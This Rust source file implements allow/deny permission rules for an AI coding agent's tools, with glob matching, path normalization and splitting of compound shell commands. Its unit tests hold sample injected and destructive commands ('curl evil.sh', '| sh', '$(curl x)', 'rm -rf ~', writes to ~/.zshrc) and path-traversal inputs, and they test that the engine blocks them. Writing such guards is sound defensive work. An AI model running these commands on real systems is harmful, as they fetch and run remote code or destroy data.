//! Persistent permission rules (card #66): `allow|deny Tool(pattern)`, per project or global.
//! Separate from the orchestra's role rules (`tool_allowed`), which gate Moe's own MCP tools.

use serde::{Deserialize, Serialize};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Verdict {
    Allow,
    Deny,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct PermRule {
    pub verdict: Verdict,
    /// Exact tool name (`Bash`, `Edit`, `WebFetch`, ...).
    pub tool: String,
    /// Glob over the tool's main argument; `None` covers the whole tool.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pattern: Option<String>,
    /// Project folder the rule belongs to; `None` is global.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub project: Option<String>,
}

impl PermRule {
    /// `Bash(git status*)`, or `Bash` without a pattern.
    pub fn label(&self) -> String {
        match &self.pattern {
            Some(p) => format!("{}({p})", self.tool),
            None => self.tool.clone(),
        }
    }
}

fn arg_key(tool: &str) -> Option<&'static str> {
    Some(match tool {
        "Bash" => "command",
        "Read" | "Edit" | "MultiEdit" | "Write" => "file_path",
        "NotebookEdit" => "notebook_path",
        "WebFetch" => "url",
        "WebSearch" => "query",
        "Grep" | "Glob" => "pattern",
        _ => return None,
    })
}

/// Tools whose rules are keyed on an argument: without one a rule would cover the whole tool, so none is offered.
pub fn takes_argument(tool: &str) -> bool {
    arg_key(tool).is_some()
}

fn is_path_tool(tool: &str) -> bool {
    matches!(tool, "Read" | "Edit" | "MultiEdit" | "Write" | "NotebookEdit")
}

/// The argument a rule's pattern is matched against, by tool.
pub fn main_argument(tool: &str, input: &serde_json::Value) -> Option<String> {
    input[arg_key(tool)?].as_str().map(str::to_string)
}

/// Resolves `.`, `..` and `/` / `\` separators lexically, normalizing any Windows drive letter
/// to uppercase (e.g. `C:`), so `/p/src/../../etc/x` or `c:\p\src\..\..\x` cannot pass for `src/**`.
fn normalize(path: &str) -> String {
    let (drive, rest) = if let Some(b) = path.as_bytes().get(..2)
        && b[0].is_ascii_alphabetic()
        && b[1] == b':'
    {
        (Some(b[0].to_ascii_uppercase() as char), &path[2..])
    } else {
        (None, path)
    };
    let rooted = rest.starts_with(['/', '\\']);
    let mut out: Vec<&str> = vec![];
    for c in rest.split(['/', '\\']) {
        match c {
            "" | "." => {}
            ".." => {
                out.pop();
            }
            c => out.push(c),
        }
    }
    let joined = out.join("/");
    match (drive, rooted) {
        (None, true) => format!("/{joined}"),
        (None, false) => joined,
        (Some(d), true) => format!("{d}:/{joined}"),
        (Some(d), false) => format!("{d}:{joined}"),
    }
}

/// `path` under `cwd`, relative to it.
fn relative<'a>(path: &'a str, cwd: &str) -> Option<&'a str> {
    let rest = path.strip_prefix(cwd.trim_end_matches('/'))?;
    if rest.is_empty() { Some(rest) } else { rest.strip_prefix('/') }
}

/// A shell command split on its control operators (`&&`, `||`, `;`, `|`, `&`, newlines, redirects, parentheses),
/// and whether it substitutes commands (backticks, `$(`).
/// shortcut: quotes are not parsed, so an operator inside quotes also splits (the parts then fail to match and the user is asked).
fn shell_parts(cmd: &str) -> (Vec<&str>, bool) {
    let parts = cmd.split(['&', '|', ';', '\n', '\r', '<', '>', '(', ')', '`']).map(str::trim).filter(|p| !p.is_empty()).collect();
    (parts, cmd.contains('`') || cmd.contains("$("))
}

/// `*` (and `**`) match any run of characters, `?` one character, `\` makes the next character literal.
/// shortcut: `*` also crosses `/`, so `src/*` covers subfolders; split `*` from `**` if that bites.
pub fn glob(pattern: &str, text: &str) -> bool {
    // (char, wildcard?)
    let mut p: Vec<(char, bool)> = vec![];
    let mut it = pattern.chars();
    while let Some(c) = it.next() {
        match c {
            '\\' => p.push((it.next().unwrap_or('\\'), false)),
            '*' | '?' => p.push((c, true)),
            c => p.push((c, false)),
        }
    }
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti, mut star, mut mark) = (0, 0, None, 0);
    while ti < t.len() {
        match p.get(pi) {
            Some(&('*', true)) => {
                star = Some(pi);
                mark = ti;
                pi += 1;
            }
            Some(&(c, wild)) if (wild && c == '?') || c == t[ti] => {
                pi += 1;
                ti += 1;
            }
            _ => match star {
                Some(s) => {
                    pi = s + 1;
                    mark += 1;
                    ti = mark;
                }
                None => return false,
            },
        }
    }
    p[pi..].iter().all(|&(c, wild)| wild && c == '*')
}

/// `text` as a pattern that matches only itself.
pub fn escape(text: &str) -> String {
    text.chars().flat_map(|c| if matches!(c, '*' | '?' | '\\') { vec!['\\', c] } else { vec![c] }).collect()
}

impl PermRule {
    /// Does the rule cover this request? Paths are normalized and also match relative to `cwd` (so `src/**` works).
    pub fn matches(&self, tool: &str, target: Option<&str>, cwd: &str) -> bool {
        if self.tool != tool {
            return false;
        }
        let Some(pat) = &self.pattern else { return true };
        let Some(target) = target else { return false };
        if !is_path_tool(tool) {
            return glob(pat, target);
        }
        let target = normalize(target);
        glob(pat, &target) || relative(&target, &normalize(cwd)).is_some_and(|r| glob(pat, r))
    }
}

/// First matching rule of one target: a project rule beats a global one, and inside a scope deny beats allow.
fn decide_one<'a>(rules: &'a [PermRule], project: &str, cwd: &str, tool: &str, target: Option<&str>) -> Option<&'a PermRule> {
    [true, false].into_iter().find_map(|scoped| {
        let mut hits: Vec<_> = rules.iter().filter(|r| r.project.is_some() == scoped && (!scoped || r.project.as_deref() == Some(project)) && r.matches(tool, target, cwd)).collect();
        hits.sort_by_key(|r| r.verdict == Verdict::Allow);
        hits.into_iter().next()
    })
}

/// The rule that answers the request, if any. `project` is the scope key, `cwd` the base of relative patterns.
/// A Bash command with control operators is allowed only when every part is allowed (and it has no
/// command substitution unless a rule covers all of Bash); deny wins if any part, or the whole, is denied.
pub fn decide<'a>(rules: &'a [PermRule], project: &str, cwd: &str, tool: &str, target: Option<&str>) -> Option<&'a PermRule> {
    let single = |t: Option<&str>| decide_one(rules, project, cwd, tool, t);
    let Some(t) = target else { return single(None) };
    let (parts, subst) = if tool == "Bash" { shell_parts(t) } else { (vec![t], false) };
    if let Some(deny) = std::iter::once(t).chain(parts.iter().copied()).find_map(|x| single(Some(x)).filter(|r| r.verdict == Verdict::Deny)) {
        return Some(deny);
    }
    // The exact command the user approved ("Always in this project") is allowed whole, operators and all.
    let in_scope = |r: &PermRule| r.project.as_deref().is_none_or(|p| p == project);
    if let Some(r) = rules.iter().find(|r| r.verdict == Verdict::Allow && r.tool == tool && r.pattern.as_deref() == Some(escape(t).as_str()) && in_scope(r)) {
        return Some(r);
    }
    let hits: Vec<_> = parts.iter().map(|p| single(Some(p))).collect::<Option<_>>()?;
    let first = *hits.first()?;
    let ok = hits.iter().all(|r| r.verdict == Verdict::Allow && (!subst || r.pattern.is_none()));
    ok.then_some(first)
}

/// What answers a request on its own: a rule, else the session's "Always allow" (a deny rule beats it).
pub fn auto_verdict<'a>(rules: &'a [PermRule], project: &str, cwd: &str, tool: &str, target: Option<&str>, session_always: bool) -> Option<(Verdict, Option<&'a PermRule>)> {
    match decide(rules, project, cwd, tool, target) {
        Some(r) => Some((r.verdict, Some(r))),
        None => session_always.then_some((Verdict::Allow, None)),
    }
}

/// The rule "Always in this project" / "Never" creates: the tool and the exact argument.
/// Paths under `cwd` are saved relative to it, so the rule also holds in the project's worktrees.
pub fn rule_from_request(verdict: Verdict, tool: &str, target: Option<&str>, project: &str, cwd: &str) -> PermRule {
    let pattern = target.map(|t| escape(&if is_path_tool(tool) { relative(&normalize(t), &normalize(cwd)).map_or_else(|| t.to_string(), str::to_string) } else { t.to_string() }));
    PermRule { verdict, tool: tool.to_string(), pattern, project: Some(project.to_string()) }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn rule(v: Verdict, tool: &str, pat: Option<&str>, project: Option<&str>) -> PermRule {
        PermRule { verdict: v, tool: tool.into(), pattern: pat.map(Into::into), project: project.map(Into::into) }
    }

    #[test]
    fn glob_basics() {
        assert!(glob("git status*", "git status"));
        assert!(glob("git status*", "git status -s"));
        assert!(!glob("git status*", "git stash"));
        assert!(glob("src/**", "src/a/b.rs"));
        assert!(glob("*.rs", "a/b.rs"));
        assert!(glob("a?c", "abc") && !glob("a?c", "ac"));
        assert!(glob("*", "") && glob("", "") && !glob("", "x"));
    }

    #[test]
    fn main_argument_per_tool() {
        assert_eq!(main_argument("Bash", &json!({"command": "ls"})).as_deref(), Some("ls"));
        assert_eq!(main_argument("Edit", &json!({"file_path": "/p/a.rs"})).as_deref(), Some("/p/a.rs"));
        assert_eq!(main_argument("WebFetch", &json!({"url": "https://x.dev"})).as_deref(), Some("https://x.dev"));
        assert_eq!(main_argument("mcp__x__y", &json!({"a": 1})), None);
    }

    #[test]
    fn tool_is_exact_and_patternless_covers_all() {
        let r = rule(Verdict::Allow, "Bash", None, None);
        assert!(r.matches("Bash", Some("anything"), "/p") && r.matches("Bash", None, "/p"));
        assert!(!r.matches("Bashful", Some("x"), "/p") && !r.matches("Edit", Some("x"), "/p"));
        let r = rule(Verdict::Allow, "Edit", Some("src/**"), None);
        assert!(r.matches("Edit", Some("/p/src/a.rs"), "/p"));
        assert!(!r.matches("Edit", Some("/p/docs/a.md"), "/p"));
        assert!(!r.matches("Edit", None, "/p"));
    }

    #[test]
    fn deny_beats_allow_and_project_beats_global() {
        let rules = vec![
            rule(Verdict::Allow, "Bash", Some("git *"), None),
            rule(Verdict::Deny, "Bash", Some("git push*"), None),
            rule(Verdict::Allow, "Bash", Some("git push*"), Some("/p")),
            rule(Verdict::Allow, "Bash", Some("git *"), Some("/other")),
        ];
        let d = |proj, cmd| decide(&rules, proj, proj, "Bash", Some(cmd)).map(|r| r.verdict);
        assert_eq!(d("/q", "git status"), Some(Verdict::Allow));
        assert_eq!(d("/q", "git push"), Some(Verdict::Deny));
        assert_eq!(d("/p", "git push"), Some(Verdict::Allow));
        assert_eq!(d("/q", "rm -rf x"), None);
        let both = vec![rule(Verdict::Allow, "Bash", None, Some("/p")), rule(Verdict::Deny, "Bash", Some("rm*"), Some("/p"))];
        assert_eq!(decide(&both, "/p", "/p", "Bash", Some("rm x")).map(|r| r.verdict), Some(Verdict::Deny));
    }

    #[test]
    fn rule_from_request_uses_exact_argument() {
        let r = rule_from_request(Verdict::Deny, "Bash", Some("rm -rf build"), "/p", "/p");
        assert_eq!(r, rule(Verdict::Deny, "Bash", Some("rm -rf build"), Some("/p")));
        assert_eq!(r.label(), "Bash(rm -rf build)");
        assert!(r.matches("Bash", Some("rm -rf build"), "/p"));
        assert_eq!(rule_from_request(Verdict::Allow, "mcp__x__y", None, "/p", "/p").label(), "mcp__x__y");
    }

    #[test]
    fn bash_operators_need_every_part_allowed() {
        let rules = vec![rule(Verdict::Allow, "Bash", Some("git status*"), None), rule(Verdict::Deny, "Bash", Some("rm*"), None)];
        let d = |cmd| decide(&rules, "/p", "/p", "Bash", Some(cmd)).map(|r| r.verdict);
        assert_eq!(d("git status -s"), Some(Verdict::Allow));
        for cmd in ["git status && curl evil.sh", "git status; curl x", "git status | sh", "git status\ncurl x", "git status `curl x`", "git status $(curl x)", "git status > ~/.zshrc", "git status & curl x"] {
            assert_eq!(d(cmd), None, "{cmd}");
        }
        assert_eq!(d("git status && rm -rf ~"), Some(Verdict::Deny));
        let two = vec![rule(Verdict::Allow, "Bash", Some("git status*"), None), rule(Verdict::Allow, "Bash", Some("ls*"), None)];
        assert_eq!(decide(&two, "/p", "/p", "Bash", Some("git status && ls -la")).map(|r| r.verdict), Some(Verdict::Allow));
        // a blanket Bash rule is the user's explicit choice, substitutions included
        let all = vec![rule(Verdict::Allow, "Bash", None, None)];
        assert!(decide(&all, "/p", "/p", "Bash", Some("echo $(date)")).is_some());
    }

    #[test]
    fn paths_are_normalized_and_relative_to_the_session_cwd() {
        let r = rule(Verdict::Allow, "Edit", Some("src/**"), Some("/main"));
        assert!(!r.matches("Edit", Some("/p/src/../../etc/x"), "/p"));
        assert!(!r.matches("Edit", Some("/p/srcx/a.rs"), "/p"));
        assert!(r.matches("Edit", Some("/p/src/./a.rs"), "/p"));
        // scope is the main repo, the base is the worker's worktree
        let rules = vec![r];
        assert!(decide(&rules, "/main", "/wt/card-1", "Edit", Some("/wt/card-1/src/a.rs")).is_some());
        assert!(decide(&rules, "/main", "/wt/card-1", "Edit", Some("/wt/card-1/../x/src/a.rs")).is_none());
        let saved = rule_from_request(Verdict::Allow, "Edit", Some("/wt/card-1/src/a.rs"), "/main", "/wt/card-1");
        assert_eq!(saved.pattern.as_deref(), Some("src/a.rs"));
        assert!(!takes_argument("mcp__x__y") && takes_argument("Edit"));
    }

    #[test]
    fn a_saved_compound_command_is_allowed_next_time() {
        let cmd = "cargo test 2>&1 | tail";
        let saved = rule_from_request(Verdict::Allow, "Bash", Some(cmd), "/p", "/p");
        let rules = vec![saved];
        assert_eq!(decide(&rules, "/p", "/p", "Bash", Some(cmd)).map(|r| r.verdict), Some(Verdict::Allow));
        // only that exact command, and only in its project
        assert!(decide(&rules, "/p", "/p", "Bash", Some("cargo test 2>&1 | tail -n 1")).is_none());
        assert!(decide(&rules, "/q", "/q", "Bash", Some(cmd)).is_none());
        // a deny rule still wins
        let both = vec![rules[0].clone(), rule(Verdict::Deny, "Bash", Some("*tail"), None)];
        assert_eq!(decide(&both, "/p", "/p", "Bash", Some(cmd)).map(|r| r.verdict), Some(Verdict::Deny));
    }

    #[test]
    fn saved_arguments_match_literally() {
        let saved = rule_from_request(Verdict::Allow, "Bash", Some("rm -rf target/*"), "/p", "/p");
        let rules = vec![saved];
        let d = |c| decide(&rules, "/p", "/p", "Bash", Some(c)).is_some();
        assert!(d("rm -rf target/*"));
        assert!(!d("rm -rf target/ ~") && !d("rm -rf target/x"));
        let url = rule_from_request(Verdict::Allow, "WebFetch", Some("https://x.dev/a?b=1"), "/p", "/p");
        assert!(url.matches("WebFetch", Some("https://x.dev/a?b=1"), "/p") && !url.matches("WebFetch", Some("https://x.dev/a2b=1"), "/p"));
        let path = rule_from_request(Verdict::Allow, "Edit", Some("/p/src/[a]*.rs"), "/p", "/p");
        assert!(path.matches("Edit", Some("/p/src/[a]*.rs"), "/p") && !path.matches("Edit", Some("/p/src/[a]x.rs"), "/p"));
        assert!(glob("a\\*b", "a*b") && !glob("a\\*b", "axb") && glob("a\\\\b", "a\\b"));
    }

    #[test]
    fn session_always_never_overrides_a_deny_rule() {
        let rules = vec![rule(Verdict::Deny, "Bash", Some("rm -rf build"), Some("/p"))];
        let v = |cmd, always| auto_verdict(&rules, "/p", "/p", "Bash", Some(cmd), always).map(|(v, _)| v);
        assert_eq!(v("rm -rf build", true), Some(Verdict::Deny));
        assert_eq!(v("ls", true), Some(Verdict::Allow));
        assert_eq!(v("ls", false), None);
    }

    #[test]
    fn notebook_edit_uses_notebook_path() {
        let input = serde_json::json!({"notebook_path": "/p/nb/demo.ipynb", "new_source": "x = 1"});
        assert_eq!(main_argument("NotebookEdit", &input).as_deref(), Some("/p/nb/demo.ipynb"));
        let rules = vec![rule(Verdict::Allow, "NotebookEdit", Some("nb/**"), Some("/p"))];
        assert_eq!(decide(&rules, "/p", "/p", "NotebookEdit", main_argument("NotebookEdit", &input).as_deref()).map(|r| r.verdict), Some(Verdict::Allow));
    }

    #[test]
    fn windows_paths_normalize_and_match_relative_to_cwd() {
        let r = rule(Verdict::Allow, "Edit", Some("src/**"), Some(r"C:\repos\moe"));
        assert!(r.matches("Edit", Some(r"C:\repos\moe\src\main.rs"), r"C:\repos\moe"));
        assert!(r.matches("Edit", Some(r"c:\repos\moe\src\main.rs"), r"C:\repos\moe"));
        assert!(r.matches("Edit", Some(r"C:\repos\moe\src\.\sub\a.rs"), r"C:\repos\moe"));
        assert!(!r.matches("Edit", Some(r"C:\repos\moe\src\..\..\Windows\win.ini"), r"C:\repos\moe"));
        assert!(!r.matches("Edit", Some(r"C:\repos\moe-other\src\main.rs"), r"C:\repos\moe"));
        let saved = rule_from_request(Verdict::Allow, "Edit", Some(r"c:\wt\card-1\src\lib.rs"), r"C:\repos\moe", r"C:\wt\card-1");
        assert_eq!(saved.pattern.as_deref(), Some("src/lib.rs"));
    }
}
